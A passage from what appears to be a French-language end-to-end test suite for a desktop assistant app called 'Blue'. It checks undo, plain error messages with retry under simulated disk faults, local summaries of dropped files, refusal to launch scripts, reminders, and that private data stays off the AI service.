    await page.evaluate(() => { window.reponsePont = null; window.bureau.ia.appeler([{ role: 'user', content: '<demande>Réfléchis longuement</demande>' }], true, 'essai-pont').then(x => { window.reponsePont = x; }, e => { window.reponsePont = { erreur: String(e && e.message || e) }; }); });
    for (let i = 0; i < 100 && !tenue; i++) await attendre(100);
    const tPont = Date.now();
    const pontIA = await page.evaluate(async () => { const b = window.bureau.ia; if (typeof b.arreter !== 'function') return { absent: true }; const inconnu = await b.arreter('inconnu'), mal = await b.arreter({ id: 'essai-pont' }), vu = await b.arreter('essai-pont'), encore = await b.arreter('essai-pont'); return { inconnu, mal, vu, encore }; });
    for (let i = 0; i < 30 && !(await page.evaluate(() => !!window.reponsePont)); i++) await attendre(100);
    const reponsePont = await page.evaluate(() => window.reponsePont), coupeePont = tenue && tenue.coupee ? tenue.coupee - tPont : null;
    chk(!!tenue && pontIA.inconnu === false && pontIA.mal === false && pontIA.vu === true && pontIA.encore === false && !!reponsePont && reponsePont.interrompu === true && coupeePont !== null && coupeePont < 1500,
      'le pont : un appel interrompu par son numéro (ia.arreter) se règle aussitôt, sa requête au service fermée ; un numéro inconnu, mal formé ou déjà servi n\'interrompt rien', { recue: !!tenue, pont: pontIA, reponsePont, coupeePont });

    console.log('═══ ANNULER (D5)');
    /* « Annuler », offert 30 s sous « C'est fait » : renommer à l'envers, remettre un fichier rangé à sa place */
    /* « Annuler » : on attend la fin réelle de ce qui se défait (l'événement blue:annule, que le cœur émet à la fin, bornée par
       delaiOutil), puis on laisse la réponse s'écrire. Sous Windows, en CI (13/11/2026), la corbeille a pris plus que la seconde
       et demie fixe d'avant, et le dossier d'une réunion préparée était encore là quand on l'a cherché */
    const cliquerAnnuler = async () => { const b = await page.waitForSelector('#blueIle [data-annuler]', { timeout: 4000 }).catch(() => null); const t = b ? await b.evaluate(x => x.textContent) : null;
      if (b) { await page.evaluate(() => { window.annulesEssai = 0; document.addEventListener('blue:annule', () => { window.annulesEssai++; }, { once: true }); }); await b.evaluate(x => x.click()); await page.waitForFunction(() => window.annulesEssai > 0, null, { polling: 100, timeout: 16000 }).catch(() => {}); }
      await attendre(1500); return t; };
    fs.writeFileSync(f('lettre.txt'), 'bonjour\n');
    r = await dire('Renomme lettre.txt en courrier.txt'); r = await confirmer();
    const renomme = fs.existsSync(f('courrier.txt')) && !fs.existsSync(f('lettre.txt')), boutonRenommer = await cliquerAnnuler();
    chk(renomme && /^Annuler/.test(boutonRenommer || '') && fs.existsSync(f('lettre.txt')) && !fs.existsSync(f('courrier.txt')) && fs.readFileSync(f('lettre.txt'), 'utf8') === 'bonjour\n', 'renommer, puis « Annuler » : le fichier reprend son nom, son contenu intact', { renomme, boutonRenommer, lettre: fs.existsSync(f('lettre.txt')) });
    r = await dire('Range lettre.txt dans Archives'); r = await confirmer();
    const range = fs.existsSync(path.join(docs, 'Archives', 'lettre.txt')), boutonRanger = await cliquerAnnuler();
    const horsRacine = await page.evaluate(async () => { try { await window.bureau.fichiers.deplacer({ r: 0, p: 'lettre.txt' }, { r: 7, p: '' }, false); return 'accepté'; } catch (x) { return 'refusé'; } });
    chk(range && /^Annuler/.test(boutonRanger || '') && fs.existsSync(f('lettre.txt')) && !fs.existsSync(path.join(docs, 'Archives', 'lettre.txt')) && horsRacine === 'refusé', 'ranger, puis « Annuler » : le fichier revient à sa place, à la racine du dossier permis (une racine inconnue reste refusée)', { range, boutonRanger, revenu: fs.existsSync(f('lettre.txt')), horsRacine });

    console.log('═══ LES ERREURS DITES SIMPLEMENT, ET « RÉESSAYER » (I56)');
    {
      /* une erreur du système telle que Node la lève (son code ; son message, en anglais, avec le chemin complet), à la
         prochaine opération `op` de fs du processus principal, une seule fois : sous Windows, un classeur ouvert dans
         Excel bloque ainsi un rangement (EBUSY) */
      const panne = (op, code) => app.evaluate((x, [op, code]) => {
        const fs = process.mainModule.require('fs'), g = global.essaiPannes = global.essaiPannes || {}, vrai = g[op] = g[op] || fs[op];
        fs[op] = function (...a) {
          fs[op] = vrai; delete g[op];
          /* une destination, seulement pour ce qui en a une (renommer, copier) */
          const appel = op.replace(/Sync$/, ''), vers = /^(rename|copyFile)$/.test(appel) ? String(a[1]) : '';
          const e = new Error(code + ': ' + ({ EBUSY: 'resource busy or locked', ENOSPC: 'no space left on device' }[code] || 'failed') + ', ' + appel + ' \'' + a[0] + '\'' + (vers ? ' -> \'' + vers + '\'' : ''));
          throw Object.assign(e, { code: code, syscall: appel, path: String(a[0]) }, vers ? { dest: vers } : {});
        };
        return true;
      }, [op, code]);
      const retablir = () => app.evaluate(() => { const fs = process.mainModule.require('fs'), g = global.essaiPannes || {}; for (const k of Object.keys(g)) { fs[k] = g[k]; delete g[k]; } return true; });
      /* qui a pris chaque question (blue:route), et si elle est restée privée */
      await page.evaluate(() => { window.routesEssai = []; document.addEventListener('blue:route', e => window.routesEssai.push(e.detail)); });
      /* les « Réessayer » de la dernière réponse, ceux du cœur : [libellé, la question reposée, privée, servi] */
      const gestesDerniere = () => page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? [...r.querySelectorAll('[data-reessayer]')].map(b => [b.textContent.replace(/\s*›$/, ''), b.dataset.reessayer, b.dataset.prive === '1', b.disabled]) : []; });
      /* la dernière réponse, écrite en entier (ses gestes posés), quand elle dit `re` ; 10 s au plus */
      const derniere = async re => {
        await page.waitForFunction(s => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return !!r && new RegExp(s).test(r.textContent) && !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled; }, re.source, { timeout: 10000 }).catch(() => {});
        await attendre(300); return (await reps()).pop() || '';
      };
      const cliquerReessayer = async () => {
        const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
        const vu = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(), b = r && r.querySelector('[data-reessayer]'); if (b) b.click(); return !!b; });
        if (!vu) return '';
        await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, n, { timeout: 10000 }).catch(() => {});
        await attendre(700);
        return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      };
      /* ni le chemin du dossier d'essai, ni le message brut de Node */
      const sansChemin = t => !t.includes(docs) && !/blue-bureau-|[\\/]Documents[\\/]|EBUSY|ENOSPC|ENOENT|resource busy|no such file|no space left/i.test(t);
      const avantI56 = recus.length;
      /* un fichier ouvert ailleurs, au moment de le renommer : la raison et quoi faire, puis « Réessayer », qui repose la
         demande telle quelle ; elle repasse par l'outil et sa carte, et reste sur le poste */
      fs.writeFileSync(f('rapport.txt'), 'le rapport\n');
      r = await dire('Renomme rapport.txt en bilan.txt');
      const carteA = /Je renomme ce fichier/.test(r);
      await panne('renameSync', 'EBUSY'); await confirmer();
      r = await derniere(/^Ce n'a pas été fait/); await retablir();
      const gestesA = await gestesDerniere();
      chk(carteA && /^Ce n'a pas été fait : « rapport\.txt » est ouvert dans une autre application ; fermez-la, puis réessayez\./.test(r) && sansChemin(r) && fs.existsSync(f('rapport.txt')) && !fs.existsSync(f('bilan.txt'))
        && gestesA.length === 1 && gestesA[0][0] === 'Réessayer' && gestesA[0][1] === 'Renomme rapport.txt en bilan.txt' && gestesA[0][2] === true,
        'un fichier ouvert dans une autre application (EBUSY) : la raison en français et quoi faire, avec le nom du fichier mais pas son chemin, et « Réessayer »', { r, gestesA });
      /* son issue réelle : la page dit elle-même l'échec (le ton echec), le cœur en tire l'issue de l'écriture ; la carte
         dit « Non enregistré. » (elle disait « Enregistré. »), et le journal des actions (« qu'as-tu fait aujourd'hui ? »)
         ne la compte pas */
      const issueA = await page.evaluate(() => ({ statut: ([...document.querySelectorAll('#blueIle .blue-carte-m')].pop() || {}).textContent || '', journal: JSON.parse(localStorage.getItem('blue.bureau.actions') || '[]').map(x => x.libelle) }));
      chk(issueA.statut === 'Non enregistré.' && !issueA.journal.includes('rapport.txt'),
        'une écriture que le bureau dit ratée l\'est aussi pour le cœur : sa carte dit « Non enregistré. », et le journal des actions ne la compte pas', issueA);
      const reessaiA = await cliquerReessayer();
      const avantConfirmerA = fs.existsSync(f('rapport.txt')) && !fs.existsSync(f('bilan.txt'));
      r = await confirmer();
      const routesA = (await page.evaluate(() => window.routesEssai)).filter(x => x.question === 'Renomme rapport.txt en bilan.txt');
      chk(/Je renomme ce fichier/.test(reessaiA) && avantConfirmerA && /C'est fait/.test(r) && fs.existsSync(f('bilan.txt')) && !fs.existsSync(f('rapport.txt'))
        && routesA.length === 2 && routesA.every(x => x.route === 'outil' && x.outil === 'fichiers' && x.prive === true) && recus.length === avantI56,
        '« Réessayer » repose la même demande : l\'outil et sa carte (rien ne bouge avant « Confirmer »), privée et sur le poste comme la première fois ; puis le fichier est renommé', { reessaiA, avantConfirmerA, r, routesA, envois: recus.length - avantI56 });
      /* c'est celui du cœur : la question restée sur le poste repart privée dès son entrée dans le fil (le bouton le porte :
         même si plus aucun outil ne la prenait, elle ne partirait pas vers le modèle), et il sert une fois ; un second clic
         sur le même bouton ne repose rien */
      const secondA = await page.evaluate(() => {
        const b = [...document.querySelectorAll('#blueIle [data-reessayer]')].find(x => x.dataset.reessayer === 'Renomme rapport.txt en bilan.txt'), bulles = () => [...document.querySelectorAll('#blueIle .blue-bulle')].filter(x => x.textContent === 'Renomme rapport.txt en bilan.txt').length, n = bulles();
        /* tel que le fil le montre, avant le second clic */
        const vu = { bouton: !!b, prive: !!b && b.dataset.prive === '1', servi: !!b && b.disabled, demander: !!b && !!b.dataset.demander, bulles: n };
        if (b) b.click();
        return Object.assign(vu, { apres: bulles() });
      });
      await attendre(600);
      chk(secondA.bouton && secondA.prive && secondA.servi && !secondA.demander && secondA.bulles === 2 && secondA.apres === 2 && recus.length === avantI56,
        'le « Réessayer » du bureau est celui du cœur : la question restée sur le poste repart privée dès son entrée dans le fil ; il sert une fois, et un second clic ne repose rien', secondA);
      /* un fichier disparu entre la carte et « Confirmer » : dit simplement ; réessayer n'y changerait rien */
      fs.writeFileSync(f('liste.txt'), 'du pain\n');
      r = await dire('Ajoute du thé à liste.txt');
      const carteB = /J'ajoute cette ligne/.test(r);
      fs.rmSync(f('liste.txt')); await confirmer();
      r = await derniere(/^Ce n'a pas été fait/);
      const gestesB = await gestesDerniere();
      chk(carteB && /^Ce n'a pas été fait : « liste\.txt » n'est plus là ; il a peut-être été renommé ou déplacé\./.test(r) && sansChemin(r) && !gestesB.length && !fs.existsSync(f('liste.txt')),
        'un fichier disparu avant « Confirmer » (ENOENT) : dit simplement, sans chemin, et sans « Réessayer », qui n\'y changerait rien', { r, gestesB });
      /* deux fichiers proposés par l'IA, l'un ouvert ailleurs : « Réessayer » repasse par l'IA (les noms masqués) et la
         même carte, où celui déjà rangé ne se coche plus */
      fs.writeFileSync(f('note-a.txt'), 'a\n'); fs.writeFileSync(f('note-b.txt'), 'b\n');
      const avantC = recus.length;
      r = await dire('Peux-tu mettre note-a.txt et note-b.txt dans Archives ?');
      const carteC = /Je range ces fichiers dans « Archives »/.test(r);
      await panne('renameSync', 'EBUSY'); await confirmer();
      r = await derniere(/n'a pas pu l'être/); await retablir();
      const gestesC = await gestesDerniere();
      chk(carteC && /^C'est fait : 1 fichier rangé dans « Archives »\. Un fichier n'a pas pu l'être : « note-a\.txt » est ouvert dans une autre application ; fermez-la, puis réessayez\./.test(r) && sansChemin(r)
        && fs.existsSync(f('note-a.txt')) && fs.existsSync(f('Archives/note-b.txt')) && gestesC.length === 1 && gestesC[0][1] === 'Peux-tu mettre note-a.txt et note-b.txt dans Archives ?' && gestesC[0][2] === false,
        'deux fichiers à ranger, l\'un ouvert dans une autre application : celui qui a pu l\'être, la raison pour l\'autre, et « Réessayer »', { r, gestesC });
      const reessaiC = await cliquerReessayer();
      const lignesC = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('.blue-coche')].map(x => [x.textContent, x.querySelector('input').disabled, x.querySelector('input').checked]) : []; });
      r = await confirmer();
      const partiC = recus.slice(avantC).join('\n');
      chk(/Je range ces fichiers/.test(reessaiC) && lignesC.length === 2 && lignesC.some(x => /note-a\.txt/.test(x[0]) && !x[1] && x[2]) && lignesC.some(x => /note-b\.txt/.test(x[0]) && /déjà dans « Archives »/.test(x[0]) && x[1] && !x[2])
        && /^C'est fait : 1 fichier rangé dans « Archives »\./.test(r) && !/n'a pas pu/.test(r) && fs.existsSync(f('Archives/note-a.txt')) && fs.existsSync(f('Archives/note-b.txt'))
        && recus.length === avantC + 2 && /FICHIER_1/.test(partiC) && !/note-a|note-b|Archives/.test(partiC),
        '« Réessayer » repasse par le même chemin (l\'IA, les noms masqués) et la même carte : le fichier déjà rangé s\'y montre sans se cocher, l\'autre est rangé', { reessaiC, lignesC, r, envois: recus.length - avantC });
      /* un disque plein au moment de garder un rappel : il n'est gardé nulle part, « Réessayer » le reprogramme une fois */
      r = await dire('Rappelle-moi dans 2 heures de sortir les poubelles');
      const carteD = /Je programme ce rappel/.test(r);
      await panne('writeFileSync', 'ENOSPC'); await confirmer();
      r = await derniere(/^Ce n'a pas été fait/); await retablir();
      const gestesD = await gestesDerniere(), fantome = (await page.evaluate(() => window.bureau.rappels.lister())).filter(x => x.texte === 'sortir les poubelles').length;
      chk(carteD && /^Ce n'a pas été fait : le disque est plein ; libérez de la place, puis réessayez\./.test(r) && sansChemin(r) && !fantome && gestesD.length === 1 && gestesD[0][1] === 'Rappelle-moi dans 2 heures de sortir les poubelles' && gestesD[0][2] === true,
        'un disque plein (ENOSPC) : le rappel n\'est gardé ni sur le disque ni en mémoire, Blue le dit simplement, avec « Réessayer »', { r, fantome, gestesD });
      const reessaiD = await cliquerReessayer(); r = await confirmer();
      const gardes = lesRappels().filter(x => x.texte === 'sortir les poubelles');
      chk(/Je programme ce rappel/.test(reessaiD) && /C'est noté/.test(r) && gardes.length === 1 && Math.abs(gardes[0].quand - (Date.now() + 2 * 36e5)) < 12e4 && recus.length === avantC + 2,
        '« Réessayer » : la carte du rappel, puis il est gardé, une seule fois, et rien ne part', { reessaiD, r, gardes });
      /* l'annuler, le disque plein : il reste, sur le disque comme en mémoire ; « Réessayer » refait la carte */
      r = await dire('Annule le rappel');
      const carteE = /Lesquels j'annule/.test(r);
      await panne('writeFileSync', 'ENOSPC'); await confirmer();
      r = await derniere(/^Ce n'a pas été fait/); await retablir();
      const gestesE = await gestesDerniere(), resteE = (await page.evaluate(() => window.bureau.rappels.lister())).filter(x => x.texte === 'sortir les poubelles').length;
      chk(carteE && /^Ce n'a pas été fait : le disque est plein ; libérez de la place, puis réessayez\./.test(r) && sansChemin(r) && resteE === 1 && lesRappels().some(x => x.texte === 'sortir les poubelles') && gestesE.length === 1 && gestesE[0][1] === 'Annule le rappel' && gestesE[0][2] === true,
        'annuler un rappel, le disque plein : il reste programmé (sur le disque comme en mémoire), Blue le dit simplement, avec « Réessayer »', { r, resteE, gestesE });
      const reessaiE = await cliquerReessayer(); r = await confirmer();
      chk(/Lesquels j'annule/.test(reessaiE) && /C'est fait : 1 rappel annulé/.test(r) && !lesRappels().some(x => x.texte === 'sortir les poubelles') && !(await page.evaluate(() => window.bureau.rappels.lister())).some(x => x.texte === 'sortir les poubelles'),
        '« Réessayer » : la carte des rappels, puis il est annulé', { reessaiE, r });
      await page.evaluate(async () => { for (const x of await window.bureau.rappels.lister()) if (x.texte === 'sortir les poubelles') await window.bureau.rappels.annuler(x.id); });
      await retablir();
    }

    console.log('═══ UN FICHIER DÉPOSÉ : CE QU\'IL CONTIENT, CALCULÉ SUR LE POSTE (C3)');
    const classeur = zip([['xl/workbook.xml', '<workbook><sheets><sheet name="Achats" sheetId="1"/><sheet name="Ventes" sheetId="2"/></sheets></workbook>', false], ['xl/worksheets/sheet1.xml', '<worksheet><dimension ref="A1:C12"/><sheetData/></worksheet>', true]]).toString('base64');
    const avantDepot = recus.length;
    const resumes = await page.evaluate(async classeur => {
      const octets = Uint8Array.from(atob(classeur), c => c.charCodeAt(0)), out = {};
      const fichiers = { csv: new File(['code;designation;lieu\nA1;table;salon\nA2;chaise;cuisine\n'], 'inventaire.csv'), md: new File(['# Courses\ndu pain\n## Le soir\ndu riz\n'], 'notes.md'), pdf: new File(['%PDF-1.4\n1 0 obj << /Type /Pages /Count 2 >> endobj\n2 0 obj << /Type /Page >> endobj\n3 0 obj << /Type /Page >> endobj\n%%EOF'], 'rapport.pdf'), xlsx: new File([octets], 'compta.xlsx') };
      for (const [k, f] of Object.entries(fichiers)) {
        const i = window.blue.ile; i.swallow(f, 400, 300);
        const t0 = performance.now(); while (i.view !== 'choose' && performance.now() - t0 < 8000) await new Promise(r => setTimeout(r, 100));
        out[k] = (document.querySelector('#blueIle [data-r="chSous"]') || document.querySelector('#blueIle [data-v="choose"] .blue-sub') || {}).textContent || ''; i.discardDrop(); await new Promise(r => setTimeout(r, 300));
      }
      return out;
    }, classeur);
    chk(/2 lignes et 3 colonnes \(code, designation, lieu\)/.test(resumes.csv) && /4 lignes.*titres : Courses, Le soir/.test(resumes.md) && /PDF.*2 pages/.test(resumes.pdf) && /2 feuilles \(Achats, Ventes\), la première sur 12 lignes et 3 colonnes/.test(resumes.xlsx), 'un fichier déposé : la carte dit ce qu\'il contient (tableau, texte et titres, pages d\'un PDF, feuilles d\'un classeur)', resumes);
    chk(recus.length === avantDepot, 'rien de ce qui est déposé ne part vers l\'IA', { avant: avantDepot, apres: recus.length });
    await page.evaluate(() => window.blue.ouvrir()); await attendre(600);

    console.log('═══ LA SÉCURITÉ DU BUREAU');
    /* un programme ou un script ne se lance jamais depuis un fichier (l'ouvrir, c'est l'exécuter, sans carte) */
    fs.writeFileSync(f('outil.bat'), 'echo non'); fs.writeFileSync(f('lancer.sh'), 'echo non'); fs.writeFileSync(f('programme'), 'echo non'); fs.chmodSync(f('programme'), 0o755);
    const programmes = await page.evaluate(async () => { const out = {}; for (const n of ['outil.bat', 'lancer.sh', 'programme', 'Archives/courses.txt']) { try { await window.bureau.fichiers.ouvrir({ r: 0, p: n }); out[n] = 'ouvert'; } catch (x) { out[n] = 'refusé'; } } return out; });
    const lances = (await app.evaluate(() => global.blueEtat.ouverts)).map(x => path.basename(x));
    chk(programmes['outil.bat'] === 'refusé' && programmes['lancer.sh'] === 'refusé' && (process.platform === 'win32' || programmes.programme === 'refusé') && programmes['Archives/courses.txt'] === 'ouvert' && !lances.includes('outil.bat') && !lances.includes('lancer.sh'), 'un programme ou un script des dossiers permis ne se lance pas ; un document s\'ouvre', { programmes, lances });
    /* les noms réservés de Windows, et un point ou une espace finale, sont refusés partout */
    const noms = await page.evaluate(async () => { const out = []; for (const n of ['CON', 'nul.txt', 'COM1.log', 'nom.', 'nom ']) { try { await window.bureau.fichiers.creer(0, n, 'x'); out.push('créé'); } catch (x) { out.push('refusé'); } } return out; });
    chk(noms.every(x => x === 'refusé'), 'un nom réservé de Windows, ou qui finit par un point ou une espace, est refusé', noms);
    /* la page n'obtient aucune permission du navigateur */
    const permission = await page.evaluate(() => Notification.requestPermission());
    chk(permission === 'denied', 'la page n\'obtient aucune permission du navigateur (notifications, micro, caméra…)', permission);

    console.log('═══ LES RAPPELS');
    r = await dire('Rappelle-moi dans 8 secondes de boire de l\'eau');
    chk(/Je programme ce rappel/.test(r), 'un rappel : une carte d\'abord', r);
    r = await confirmer();
    const programme = JSON.parse(fs.readFileSync(path.join(donnees, 'rappels.json'), 'utf8'));
    chk(programme.length === 1 && programme[0].texte === 'boire de l\'eau' && /C'est noté/.test(r), 'confirmé, il est gardé', { programme, r });
    await page.waitForFunction(() => /Rappel : boire de l'eau/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 14000 }).catch(() => {});
    const sonne = await app.evaluate(() => global.blueEtat.sonnes.map(x => x.texte));
    const dit = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
    chk(sonne.includes('boire de l\'eau') && /Rappel : boire de l'eau/.test(dit) && JSON.parse(fs.readFileSync(path.join(donnees, 'rappels.json'), 'utf8')).length === 0, 'à l\'heure, le système notifie, Blue le dit, et le rappel est retiré', { sonne, dit });
    /* sous un rappel dit, de quoi le reporter : la demande passe par l'outil rappel et sa carte, comme si la personne
       l'avait tapée (« dans une heure » compris) */
    await ditEnEntier(/^Rappel : boire de l'eau/);
    const gestesDe = re => page.evaluate(s => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => new RegExp(s).test(x.textContent)).pop(); return r ? [...r.querySelectorAll('[data-demander]')].map(b => [b.textContent.replace(/\s*›$/, ''), b.dataset.demander]) : []; }, re.source);
    const reporter = async (re, libelle) => {
      const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await page.evaluate(([s, lb]) => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => new RegExp(s).test(x.textContent)).pop(); const b = r && [...r.querySelectorAll('[data-demander]')].find(x => x.textContent.startsWith(lb)); if (b) b.click(); }, [re.source, libelle]);
      await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, n, { timeout: 8000 }).catch(() => {});
      await attendre(700);
      const carte = (await reps()).pop() || '';
      return { carte: carte, apres: await confirmer() };
    };
    const toutAnnuler = () => page.evaluate(async () => { for (const x of await window.bureau.rappels.lister()) await window.bureau.rappels.annuler(x.id); });
    /* d'autres façons de le demander : « Mets un rappel demain matin pour … », « Rappelle-moi dans 2h30 de … » (avant :
       la première n'était pas un rappel, la seconde répondait « Quand ? ») */
    const demandes = [];
    for (const [q, attendu] of [['Mets un rappel demain matin pour la réunion avec Awa', () => { const d = new Date(); d.setDate(d.getDate() + 1); d.setHours(9, 0, 0, 0); return d.getTime(); }], ['Rappelle-moi dans 2h30 de sortir le linge', () => Date.now() + 150 * 6e4]]) {
      const carte = await dire(q), apres = await confirmer(), l = lesRappels().filter(x => x.texte !== 'boire de l\'eau'), x = l[l.length - 1] || {};
      demandes.push({ q, carte: carte.slice(0, 60), apres: apres.slice(0, 50), texte: x.texte, ecart: x.quand ? Math.round(Math.abs(x.quand - attendu()) / 1000) : null });
      await page.evaluate(async id => { if (id) await window.bureau.rappels.annuler(id); }, x.id || null);
    }
    chk(demandes.every(d => /Je programme ce rappel/.test(d.carte) && /C'est noté/.test(d.apres) && d.ecart !== null && d.ecart < 120) && demandes[0].texte === 'la réunion avec Awa' && demandes[1].texte === 'sortir le linge',
      'un rappel se demande aussi « Mets un rappel demain matin pour … » (demain, 9 h) ou « dans 2h30 », avec le bon texte', demandes);
    const reportsEau = await gestesDe(/^Rappel : boire de l'eau/), uneHeure = await reporter(/^Rappel : boire de l'eau/, 'Dans une heure'), reporte = lesRappels();
    chk(reportsEau.map(g => g[0]).join('|') === 'Dans 10 minutes|Dans une heure|Demain à 9h' && reportsEau[1][1] === 'Rappelle-moi dans une heure de boire de l\'eau' && /^Rappelle-moi demain à 9h de boire de l'eau$/.test(reportsEau[2][1])
      && /Je programme ce rappel \?/.test(uneHeure.carte) && reporte.length === 1 && reporte[0].texte === 'boire de l\'eau' && Math.abs(reporte[0].quand - (Date.now() + 36e5)) < 12e4 && /C'est noté/.test(uneHeure.apres),
      'sous le rappel dit : « Dans 10 minutes », « Dans une heure », « Demain à 9h » ; « Dans une heure » passe par la carte du rappel, puis il revient dans une heure', { reportsEau, uneHeure, reporte });
    await toutAnnuler();
    /* les rappels manqués au démarrage se reportent ensemble : une carte, une ligne par rappel */
    const reportsAbsence = await gestesDe(/^Pendant votre absence :\n• arroser/), dix = await reporter(/^Pendant votre absence :\n• arroser/, 'Dans 10 minutes'), reportes = lesRappels();
    chk(reportsAbsence.length === 3 && reportsAbsence[0][1] === 'Rappelle-moi dans 10 minutes : arroser les plantes ; appeler le garage' && /Je programme ces 2 rappels/.test(dix.carte)
      && reportes.map(x => x.texte).sort().join('|') === 'appeler le garage|arroser les plantes' && reportes.every(x => Math.abs(x.quand - (Date.now() + 6e5)) < 12e4) && /je vous les rappelle/.test(dix.apres),
      'les rappels manqués se reportent ensemble : « Dans 10 minutes », une carte avec une ligne pour chacun, puis chacun revient dans 10 minutes', { reportsAbsence, dix, reportes });
    await toutAnnuler();
    /* le rappel dit est à la personne : la question suivante part vers l'IA sans lui (D7), ni ses reports */
    const avantQuestion = recus.length; r = await dire('Quelle est la capitale du Pérou ?');
    const parti = recus.slice(avantQuestion).join('\n');
    chk(recus.length > avantQuestion && !/boire|arroser|garage/.test(parti), 'le rappel dit reste sur le poste : la question suivante part vers l\'IA sans lui', { appels: recus.length - avantQuestion, fuite: /boire|arroser|garage/.test(parti), r });

    console.log('═══ LES RAPPELS QUI REVIENNENT, ET LEUR LISTE (D8)');
    const lireRappels = () => JSON.parse(fs.readFileSync(path.join(donnees, 'rappels.json'), 'utf8'));
    r = await dire('Rappelle-moi tous les lundis à 9h de faire le point');
    const carteRepete = /Je programme ce rappel/.test(r) && /tous les lundis à 09:00/.test(r);
    r = await confirmer();
    const rep = lireRappels().find(x => x.texte === 'faire le point'), d0 = rep && new Date(rep.quand);
    chk(carteRepete && rep && rep.repete && rep.repete.jours.join() === '1' && d0.getDay() === 1 && d0.getHours() === 9 && d0.getMinutes() === 0 && rep.quand > Date.now() && rep.quand - Date.now() <= 7 * 864e5 + 36e5, 'un rappel qui revient (« tous les lundis à 9h ») : une carte, puis il est gardé avec sa prochaine fois, un lundi à 9 h', { carteRepete, r, rep });
    r = await dire('Mes rappels');
    chk(/tous les lundis à 09:00, faire le point/.test(r), '« mes rappels » les liste, avec leur répétition', r);
    /* des listes sur lesquelles on agit (le propriétaire, 14/11/2026) : les gestes posés au bout des lignes de la dernière
       réponse (leur libellé est dans `data-l`, hors du texte), et un clic sur l'un d'eux, sa ligne dite par son texte */
    const lignesRep = () => page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? [...r.querySelectorAll('.blue-txt .blue-l')].map(l => ({ t: l.textContent, g: [...l.querySelectorAll('.blue-go-l')].map(b => [b.dataset.l, b.dataset.href ? 'lien' : b.dataset.demander ? 'demande' : '', b.dataset.demander || b.dataset.href || '']) })) : []; });
    const cliquerSur = (re, lb) => page.evaluate(([s, lb]) => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(), l = r && [...r.querySelectorAll('.blue-txt .blue-l')].find(x => new RegExp(s).test(x.textContent)), b = l && [...l.querySelectorAll('.blue-go-l')].find(x => x.dataset.l === lb); if (b) b.click(); return !!b; }, [re.source, lb]);
    /* « Supprimer » au bout de chaque rappel : son clic demande « Annule le rappel « … » », et la carte ne montre que
       celui-là, coché ; à « Confirmer », lui seul s'en va */
    await page.evaluate(q => window.bureau.rappels.programmer({ quand: q, texte: 'sortir la poubelle' }), Date.now() + 5 * 36e5);
    r = await dire('Mes rappels');
    const lr = await lignesRep(), nAvantSup = lesRappels().length, clicSup = await cliquerSur(/sortir la poubelle/, 'Supprimer');
    await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
    const carteSup = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(), c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? { texte: (r ? r.textContent : '') + ' ' + c.textContent, lignes: [...c.querySelectorAll('input[type=checkbox]')].map(x => x.checked) } : null; });
    const finSup = await confirmer(), apresSup = lesRappels();
    const lignesR = lr.filter(l => /^• /.test(l.t));
    chk(lignesR.length >= 2 && lignesR.every(l => l.g.length === 1 && l.g[0][0] === 'Supprimer' && l.g[0][1] === 'demande') && lignesR.some(l => /sortir la poubelle/.test(l.t) && l.g[0][2] === 'Annule le rappel « sortir la poubelle »')
      && clicSup && !!carteSup && /J'annule ce rappel \?/.test(carteSup.texte) && /sortir la poubelle/.test(carteSup.texte) && !/faire le point/.test(carteSup.texte) && carteSup.lignes.join() === 'true'
      && /1 rappel annulé/.test(finSup) && apresSup.length === nAvantSup - 1 && !apresSup.some(x => x.texte === 'sortir la poubelle') && apresSup.some(x => x.texte === 'faire le point'),
      '« Supprimer » au bout de chaque rappel de la liste : la carte ne montre que celui-là, coché ; lui seul s\'en va', { lr, carteSup, finSup, apres: apresSup.map(x => x.texte) });
    /* son heure, provoquée ici (en essai) : la notification, puis il reste, pour le lundi suivant */
    const sonnes0 = await app.evaluate(() => global.blueEtat.sonnes.length);
    const declenche = await app.evaluate((e, id) => !!(global.blueEtat.declencher && global.blueEtat.declencher(id)), rep ? rep.id : '');
    await page.waitForFunction(() => /Rappel : faire le point/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 8000 }).catch(() => {});
    const suite = rep && lireRappels().find(x => x.id === rep.id), d1 = suite && new Date(suite.quand), sonnes1 = await app.evaluate(() => global.blueEtat.sonnes.length);
    const ditRepete = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
    chk(declenche && suite && d1.getDay() === 1 && d1.getHours() === 9 && suite.quand > rep.quand && suite.quand - rep.quand <= 7 * 864e5 + 36e5 && /Rappel : faire le point/.test(ditRepete) && sonnes1 === sonnes0 + 1, 'à son heure, la notification et Blue qui le dit, puis il reste, pour le lundi suivant', { declenche, avant: rep && rep.quand, suite: suite && suite.quand, ditRepete });
    r = await dire('Annule le rappel'); r = await confirmer();
    chk(!!rep && !lireRappels().some(x => x.id === rep.id), 'annulé, il ne revient plus', { r, reste: lireRappels() });

    console.log('═══ APRÈS UNE VEILLE');
